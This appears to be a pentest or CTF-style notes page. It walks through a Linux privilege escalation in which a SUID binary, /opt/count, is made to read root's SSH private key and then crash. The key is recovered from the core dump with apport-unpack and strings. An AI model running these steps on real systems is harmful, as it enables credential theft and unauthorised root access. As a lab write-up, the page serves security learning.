---
title: "SUID /opt/count Core Dump Analysis | Linux Privilege Escalation"
description: >-
  SUID - Memory Dump (/opt/count) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: id-card
layout:
  title:
    visible: true
---

# SUID Core Dump

## What It Is

SUID binaries execute with the privileges of their owner, often root. A vulnerable, outdated, or overly flexible SUID binary can read protected files, spawn a privileged shell, or execute attacker-controlled code. This specific page focuses on **SUID - Memory Dump (/opt/count)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
find / -perm -4000 -type f 2>/dev/null
```

## Examples
Use the following command to look for SUID privileges available to our user:

```bash
find / -perm -4000 2>/dev/null
```

We find a rare file located in `/opt/count`, owned by `root`.

<figure><img src="../../.gitbook/assets/image (2319).png" alt=""><figcaption></figcaption></figure>

When this binary runs, it asks for a file, then prints the total number of characters, words, and lines. The script reads the file content and displays its properties.

<figure><img src="../../.gitbook/assets/image (2320).png" alt="" width="563"><figcaption></figcaption></figure>

### Core Dump Binary

By examining the source code, we can observe that a core dump is generated, temporarily storing the content in case of error.

<figure><img src="../../.gitbook/assets/image (2321).png" alt=""><figcaption></figcaption></figure>

Errors are saved in the `/var/crash` directory. Here's how to create a core dump:

1.  **Enter file or directory name:**

    ```bash
    Enter source file/directory name: /root/.ssh/id_rsa
    ```

    (SSH root key) 
2.  **Save results in a file? **

    ```css
    Save results to a file? [y/N]: ^Z
    ```

    (Background) 
3.  **Get the PID:**

    ```bash
    ps
    ```

    _(Copy the PID)_
4.  **Kill the process:**

    ```bash
    kill -BUS 'PID'
    ```
5.  **Relaunch the binary:**

    ```bash
    fg
    ```
6.  **Check core dumps directory:**

    ```bash
    ls -l /var/crash
    ```

    (A new file appears: `_opt_count.1000.crash`) 

<figure><img src="../../.gitbook/assets/image (2322).png" alt=""><figcaption></figcaption></figure>

We now have a base64 core dump containing the root SSH key.

<figure><img src="../../.gitbook/assets/image (2323).png" alt=""><figcaption></figcaption></figure>

### apport-unpack

To extract the information, we will use `apport-unpack`:

```bash
apport-unpack /var/crash/_opt_count.1000.crash /tmp/ssh
```

Then we will list the contents of the file in `/tmp/ssh/coredump` using `strings`:

<figure><img src="../../.gitbook/assets/image (2324).png" alt=""><figcaption></figcaption></figure>

We find the SSH root key

<figure><img src="../../.gitbook/assets/image (2325).png" alt=""><figcaption></figcaption></figure>
